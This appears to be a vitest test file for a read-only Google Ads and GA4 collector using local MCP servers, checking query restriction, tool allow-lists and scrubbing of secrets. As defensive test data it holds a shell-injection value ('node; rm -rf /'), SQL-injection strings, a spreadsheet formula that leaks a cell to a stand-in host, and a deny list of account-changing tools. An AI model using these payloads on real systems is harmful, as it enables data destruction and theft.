import { describe, it, expect } from 'vitest';
import { mkdtempSync, readFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { queries, toGaql, assertReadOnly, get, rowsOf, mapAccount } from '../src/collect/gaql';
import { connect } from '../src/collect/mcp';
import { LiveCollector, CollectorConfig, aliasOf, aliasSalt, probeTools, shapeOf, sanitize, csvCell } from '../src/collect/live';
import { runEngine } from '../src/engine/run';
import { defaultParams } from '../src/engine/params';
import { provisionalGoal } from '../src/engine/plan';

const ASOF = '2026-10-01', FAKE = ['test/fixtures/fake-mcp.mjs'];
const cfg = (extra: Record<string, unknown> = {}) => CollectorConfig.parse({ ads: { command: 'node', args: FAKE, tool: 'search', mode: 'gaql', managerId: '999-999-9999', ...extra } });

describe('questions the desk may ask', () => {
  it('are all plain read queries, and anything else is refused before it is sent', () => {
    for (const q of Object.values(queries(ASOF))) expect(assertReadOnly(toGaql(q))).toMatch(/^SELECT /);
    for (const bad of ['UPDATE campaign SET x', 'SELECT campaign.id FROM campaign; DROP', 'select campaign.id from campaign', "SELECT campaign.id FROM campaign WHERE campaign.name = 'x'; y", 'SELECT * FROM campaign', ''])
      expect(() => assertReadOnly(bad), bad).toThrow(/refused/);
  });
  it('rows are read the same in camelCase, snake_case and flat shapes', () => {
    for (const row of [{ campaign: { targetCpa: { targetCpaMicros: '5000000' } } }, { campaign: { target_cpa: { target_cpa_micros: 5000000 } } }, { 'campaign.target_cpa.target_cpa_micros': '5000000' }])
      expect(Number(get(row, 'campaign.target_cpa.target_cpa_micros'))).toBe(5000000);
    const rows = [{ a: 1 }];
    for (const shape of [{ content: [{ type: 'text', text: JSON.stringify(rows) }] }, { structuredContent: { results: rows } }, { content: [{ type: 'text', text: JSON.stringify({ rows }) }] }, rows]) expect(rowsOf(shape)).toEqual(rows);
    expect(() => rowsOf({ content: [{ type: 'text', text: 'Error: quota' }] })).toThrow();
    expect(rowsOf({ content: [{ type: 'text', text: '[]' }] })).toEqual([]);
  });
  it('one account maps to schema rows: money in euro, search terms merged per campaign, other campaign kinds left out', () => {
    const m = mapAccount('acc-abc', 'Shop', 'ecommerce', ASOF, {
      campaigns: [{ 'campaign.id': '11', 'campaign.name': 'A', 'campaign.status': 'ENABLED', 'campaign.advertising_channel_type': 'SEARCH', 'campaign.bidding_strategy_type': 'MAXIMIZE_CONVERSION_VALUE', 'campaign.maximize_conversion_value.target_roas': 4.5, 'campaign_budget.amount_micros': '12340000' },
        { 'campaign.id': '12', 'campaign.status': 'ENABLED', 'campaign.advertising_channel_type': 'DISPLAY' }],
      daily: [{ 'campaign.id': '11', 'segments.date': '2026-09-30', 'metrics.impressions': '10', 'metrics.clicks': '3', 'metrics.cost_micros': '1500000', 'metrics.conversions': 0.5, 'metrics.conversions_value': 20 },
        { 'campaign.id': '11', 'segments.date': '2026-10-01', 'metrics.clicks': '9' }, { 'campaign.id': '12', 'segments.date': '2026-09-30', 'metrics.clicks': '9' }],
      terms: [{ 'campaign.id': '11', 'search_term_view.search_term': 'Red Shoes', 'metrics.clicks': '2', 'metrics.cost_micros': '1000000' }, { 'campaign.id': '11', 'search_term_view.search_term': 'red shoes', 'metrics.clicks': '3', 'metrics.cost_micros': '500000' }],
      conversionActions: [], ads: [], changes: [] });
    expect(m.campaigns).toHaveLength(1); expect(m.campaigns[0]).toMatchObject({ dailyBudget: 12.34, bidStrategy: 'target_roas', bidTarget: 4.5, status: 'enabled' });
    expect(m.daily).toEqual([{ date: '2026-09-30', clientId: 'acc-abc', campaignId: m.campaigns[0]!.id, impressions: 10, clicks: 3, cost: 1.5, conversions: 0.5, convValue: 20, lostIsBudget: null }]);
    expect(m.searchTerms).toHaveLength(1); expect(m.searchTerms[0]).toMatchObject({ term: 'red shoes', clicks: 5, cost: 1.5 });
    expect(m.notes.join(' ')).toMatch(/1 campaigns/);
  });
});

describe('what the owner may share and what is written locally', () => {
  it('shapes, tool descriptions and the accounts list never carry account numbers, tokens or formulas', () => {
    const out = JSON.stringify(shapeOf({ structuredContent: { 'customers/1234567890': [{ 'token ya29.a0AfH6SMBxsecret': 1 }], 'AW-987654321': 'x', campaign: { name: 'Secret' } } }));
    expect(out).not.toMatch(/1234567890|ya29|987654321|Secret/); expect(out).toMatch(/campaign/);
    expect(JSON.stringify(sanitize({ properties: { customer_id: { description: 'e.g. 123-456-7890 or AW-123456789' } } }))).not.toMatch(/123|AW-/);
    expect(csvCell('=HYPERLINK("http://x.example/?d="&B3) 123-456-7890')).not.toMatch(/^"=|123-456|http/);
    expect(csvCell('ACME\nacc-aaaaaaaaaa,ACME (moved here),read')).not.toMatch(/\n/);
  });
  it('a configuration that names a tool which changes accounts, or smuggles extra arguments, is refused', () => {
    for (const tool of ['update_campaign_budget', 'mutate', 'create_campaign', 'pause_ads', 'set_budget', 'add_negative'])
      expect(() => CollectorConfig.parse({ ads: { command: 'node', tool, mode: 'gaql', customers: ['111-111-1111'] } }), tool).toThrow();
    for (const k of ['operations', 'validate_only', 'partial_failure', 'query'])
      expect(() => CollectorConfig.parse({ ads: { command: 'node', tool: 'search', mode: 'gaql', customers: ['111-111-1111'], extraArgs: { [k]: true } } }), k).toThrow();
    expect(() => assertReadOnly("SELECT campaign.id FROM campaign WHERE campaign.name = 'x'\nUNION")).toThrow();
  });
  it('round 12: only read tools, only known arguments; numbers and errors in shared output are scrubbed; terms merge on their kept form', () => {
    for (const tool of ['api_request', 'execute_mutation', 'run_mutation', 'setBudget', 'change_campaign', 'modify_budget', 'post', 'list_accounts'])
      expect(() => CollectorConfig.parse({ ads: { command: 'node', tool, mode: 'gaql', customers: ['111-111-1111'] } }), tool).toThrow();
    for (const tool of ['search', 'search_stream', 'execute_gaql', 'run_query']) expect(() => CollectorConfig.parse({ ads: { command: 'node', tool, mode: 'gaql', customers: ['111-111-1111'] } }), tool).not.toThrow();
    for (const extra of [{ method: 'POST' }, { path: 'x' }, { body: '{}' }, { login_customer_id: 'mutate' }])
      expect(() => CollectorConfig.parse({ ads: { command: 'node', tool: 'search', mode: 'gaql', customers: ['111-111-1111'], extraArgs: extra } }), JSON.stringify(extra)).toThrow();
    expect(JSON.stringify(sanitize({ default: 1234567890, examples: [1234567890, 9876543210], max: 100 }))).not.toMatch(/1234567890|9876543210/);
    const m = mapAccount('acc-abc', 'Shop', 'leadgen', ASOF, { campaigns: [{ 'campaign.id': '11', 'campaign.status': 'ENABLED', 'campaign.advertising_channel_type': 'SEARCH' }], daily: [],
      terms: [{ 'campaign.id': '11', 'search_term_view.search_term': 'cheap shoes', 'metrics.clicks': '2' }, { 'campaign.id': '11', 'search_term_view.search_term': 'cheap  shoes', 'metrics.clicks': '3' }, { 'campaign.id': '11', 'search_term_view.search_term': '\uFF43heap shoes', 'metrics.clicks': '4' }], conversionActions: [], ads: [], changes: [] });
    expect(m.searchTerms).toHaveLength(1); expect(m.searchTerms[0]).toMatchObject({ term: 'cheap shoes', clicks: 9 });
  });
  it('one account with an odd row fails alone; the others are still read', async () => {
    const m = mapAccount('acc-abc', 'Shop', 'leadgen', ASOF, { campaigns: [{ 'campaign.id': '11', 'campaign.name': 'x'.repeat(400), 'campaign.status': 'ENABLED', 'campaign.advertising_channel_type': 'SEARCH', 'campaign_budget.amount_micros': '1000000' }, { 'campaign.id': '11', 'campaign.status': 'ENABLED', 'campaign.advertising_channel_type': 'SEARCH' }],
      daily: [{ 'campaign.id': '11', 'segments.date': '2026-09-30', 'metrics.cost_micros': '-5000000', 'metrics.conversions': -2 }, { 'campaign.id': '11', 'segments.date': '', 'metrics.clicks': '3' }], terms: [], conversionActions: [], ads: [], changes: [] });
    expect(m.campaigns).toHaveLength(1); expect(m.daily).toHaveLength(1); expect(m.daily[0]).toMatchObject({ cost: 0, conversions: 0 });
  });
});

describe('talking to a local MCP server', () => {
  it('only tools on the allow-list can be called; the probe lists tools without calling any', async () => {
    const log = join(mkdtempSync(join(tmpdir(), 'mcp-')), 'calls.log');
    process.env.MCP_FAKE_LOG = log;
    const tools = await probeTools('node', FAKE); expect(tools.map((t) => t.name)).toEqual(['search', 'update_campaign_budget']);
    const c = connect('node', FAKE, ['search']);
    await expect(c.call('update_campaign_budget', { amount: 1 })).rejects.toThrow(/allow-list/);
    c.close(); expect(existsSync(log)).toBe(false); // nothing reached the server
    expect(() => connect('node; rm -rf /', [], [])).toThrow(/unexpected characters/);
    expect(JSON.stringify(shapeOf({ content: [{ type: 'text', text: JSON.stringify([{ campaign: { id: '123', name: 'Secret client' } }]) }] }))).not.toMatch(/Secret client|123/);
  });
  it('reads only euro accounts with spend, keeps going when one account fails, and never lets an account number or a secret through', async () => {
    const log = join(mkdtempSync(join(tmpdir(), 'mcp-')), 'calls.log'); process.env.MCP_FAKE_LOG = log;
    const salt = aliasSalt(mkdtempSync(join(tmpdir(), 'keys-'))), col = new LiveCollector(cfg(), salt);
    const snap = await col.fetchSnapshot(ASOF), text = JSON.stringify(snap);
    const shop = aliasOf(salt, '1111111111'), broken = aliasOf(salt, '4444444444');
    expect(snap.clients.map((c) => c.id).sort()).toEqual([shop, broken].sort());
    expect(col.accounts.map((a) => a.note)).toEqual(['read', 'no spend in the last 30 days: not read', 'currency USD: not read yet (euro accounts only)', expect.stringMatching(/^failed/)]);
    expect(snap.sources.find((s) => s.clientId === broken)).toMatchObject({ ok: false }); expect(snap.sources.find((s) => s.clientId === shop)!.ok).toBe(true);
    for (const leak of ['1111111111', '4444444444', '444-444-4444', '9999999999', 'AbCdEfGhIjKlMnOpQrStUv', 'AW-123456789', 'ya29', '20000000001', '2000000002']) expect(text, leak).not.toContain(leak);
    expect(snap.campaigns).toHaveLength(2); expect(snap.campaigns.find((k) => k.bidTarget === 25.5)).toMatchObject({ learning: true, bidStrategy: 'target_cpa', dailyBudget: 45 });
    expect(snap.campaigns[0]!.name).not.toMatch(/"/); expect(snap.daily).toHaveLength(200);
    expect(snap.searchTerms.map((t) => t.term)).toEqual(['cheap shoes']); expect(snap.searchTerms[0]).toMatchObject({ clicks: 50, conversions: 1 });
    expect(snap.ads.find((a) => a.approval === 'disapproved')!.topic).toBe('DESTINATION_NOT_WORKING');
    expect(snap.changes.map((c) => [c.resource, c.oldValue, c.newValue])).toEqual([['campaign_budget', '30', '45'], ['negative_keyword', '', 'free shoes']]);
    // every call that reached the server was a read through the one allowed tool
    const calls = readFileSync(log, 'utf8').trim().split('\n').map((l) => JSON.parse(l));
    expect(calls.length).toBeGreaterThan(8); expect(calls.every((c) => c.name === 'search' && /^SELECT /.test(c.arguments.query))).toBe(true);
    // the desk runs on it: a shop with no plan gets a provisional goal from its own figures, and the engine does not throw
    const g = provisionalGoal(snap, shop, defaultParams()); expect(g.goal).toMatchObject({ kind: 'roas', status: 'provisional' });
    const r = runEngine(snap, [g.goal!], defaultParams()); expect(r.clients).toHaveLength(2);
  }, 30_000);
  it('a server that cannot be started or does not answer gives a plain error, not a hang', async () => {
    const col = new LiveCollector(cfg({ command: 'definitely-not-a-program' }), 'a'.repeat(32));
    await expect(col.fetchSnapshot(ASOF)).rejects.toThrow(/MCP server/);
  });
});

describe('round 13: collector hygiene', () => {
  it('ids keep only the last part of a resource name; a long account name is cut, never drops the account; the MCP program gets no unrelated secrets', () => {
    const empty = { campaigns: [], daily: [], terms: [], conversionActions: [], ads: [], changes: [] };
    const rows = { ...empty, campaigns: [{ campaign: { id: 'customers/1234567890/campaigns/5', name: 'Shop', status: 'ENABLED', advertisingChannelType: 'SEARCH', biddingStrategyType: 'MAXIMIZE_CONVERSIONS' }, campaignBudget: { amountMicros: '10000000' } }] };
    const m = mapAccount('acct-a', 'x'.repeat(400), 'leadgen', '2026-03-01', rows as never);
    expect(m.client.name.length).toBeLessThanOrEqual(280);
    for (const k of m.campaigns) expect(k.id).toBe('acct-a-kf');
    const src = readFileSync('src/collect/mcp.ts', 'utf8');
    expect(src).toMatch(/spawn\(command, args, \{[^}]*env \}/);
  });
});

describe('round 15: a budget change with a missing old amount', () => {
  it('is not recorded, so no card can ever say "back to €0" or "€1 a day" from missing data', () => {
    const empty = { campaigns: [], daily: [], terms: [], conversionActions: [], ads: [], changes: [] };
    const camp = { campaign: { id: '5', name: 'Shop', status: 'ENABLED', advertisingChannelType: 'SEARCH', biddingStrategyType: 'MAXIMIZE_CONVERSIONS' }, campaignBudget: { amountMicros: '50000000' } };
    const change = (oldR: unknown) => ({ changeEvent: { changeDateTime: '2026-02-20 10:00:00', changeResourceType: 'CAMPAIGN_BUDGET', campaign: 'customers/1/campaigns/5', oldResource: oldR, newResource: { campaignBudget: { amountMicros: '50000000' } } } });
    const missing = mapAccount('acct-a', 'Shop', 'leadgen', '2026-03-01', { ...empty, campaigns: [camp], changes: [change({})] } as never);
    expect(missing.changes.filter((c) => c.resource === 'campaign_budget')).toEqual([]);
    const known = mapAccount('acct-a', 'Shop', 'leadgen', '2026-03-01', { ...empty, campaigns: [camp], changes: [change({ campaignBudget: { amountMicros: '20000000' } })] } as never);
    expect(known.changes.filter((c) => c.resource === 'campaign_budget').map((c) => [c.oldValue, c.newValue])).toEqual([['20', '50']]);
  });
});

describe('GA4 through its own local MCP server (optional, read-only)', () => {
  const ga4 = (properties: Record<string, string>, tool = 'run_report') => ({ command: 'node', args: ['test/fixtures/fake-ga4.mjs'], tool, properties });
  it('only a reading tool is accepted, and properties are plain numbers keyed by account alias', () => {
    for (const tool of ['update_property', 'create_report', 'run_report_and_delete', 'set_data_retention']) expect(() => CollectorConfig.parse({ ads: { command: 'node', tool: 'search', mode: 'gaql', customers: ['111-111-1111'] }, ga4: ga4({}, tool) }), tool).toThrow();
    for (const props of [{ 'acc-abcdefghij': 'G-ABCDE12345' }, { 'acc-abcdefghij': '12' }, { '1111111111': '123456789' }] as Record<string, string>[])
      expect(() => CollectorConfig.parse({ ads: { command: 'node', tool: 'search', mode: 'gaql', customers: ['111-111-1111'] }, ga4: ga4(props) }), JSON.stringify(props)).toThrow();
  });
  it('reads daily sessions and key events for mapped accounts; a failing property is a failed GA4 source, never a failed account', async () => {
    const salt = aliasSalt(mkdtempSync(join(tmpdir(), 'keys-'))), shop = aliasOf(salt, '1111111111');
    const log = join(mkdtempSync(join(tmpdir(), 'ga4log-')), 'calls.log'); process.env.MCP_FAKE_GA4_LOG = log;
    const c = CollectorConfig.parse({ ads: { command: 'node', args: FAKE, tool: 'search', mode: 'gaql', customers: ['111-111-1111'] }, ga4: ga4({ [shop]: '123456789' }) });
    const snap = await new LiveCollector(c, salt).fetchSnapshot(ASOF);
    const rows = snap.ga4Daily.filter((g) => g.clientId === shop);
    expect(rows.length).toBe(100); // the malformed and negative rows are left out
    expect(rows.every((g) => g.date < ASOF && Number.isFinite(g.sessions) && g.keyEvents >= 0)).toBe(true);
    expect(snap.sources.some((s) => s.source === 'ga4' && s.clientId === shop && s.ok)).toBe(true);
    const calls = readFileSync(log, 'utf8').trim().split('\n').map((l) => JSON.parse(l));
    expect(calls.every((x) => x.name === 'run_report')).toBe(true);
    const bad = CollectorConfig.parse({ ads: { command: 'node', args: FAKE, tool: 'search', mode: 'gaql', customers: ['111-111-1111'] }, ga4: ga4({ [shop]: '999999999' }) });
    const snap2 = await new LiveCollector(bad, salt).fetchSnapshot(ASOF), text = JSON.stringify(snap2);
    expect(snap2.sources.some((s) => s.source === 'ga4' && !s.ok)).toBe(true);
    expect(snap2.sources.some((s) => s.source === 'google_ads' && s.clientId === shop && s.ok)).toBe(true);
    expect(text).not.toMatch(/999999999|G-ABCDE12345|PERMISSION_DENIED/);
    expect(text).not.toMatch(/123456789/);
  }, 60_000);
});
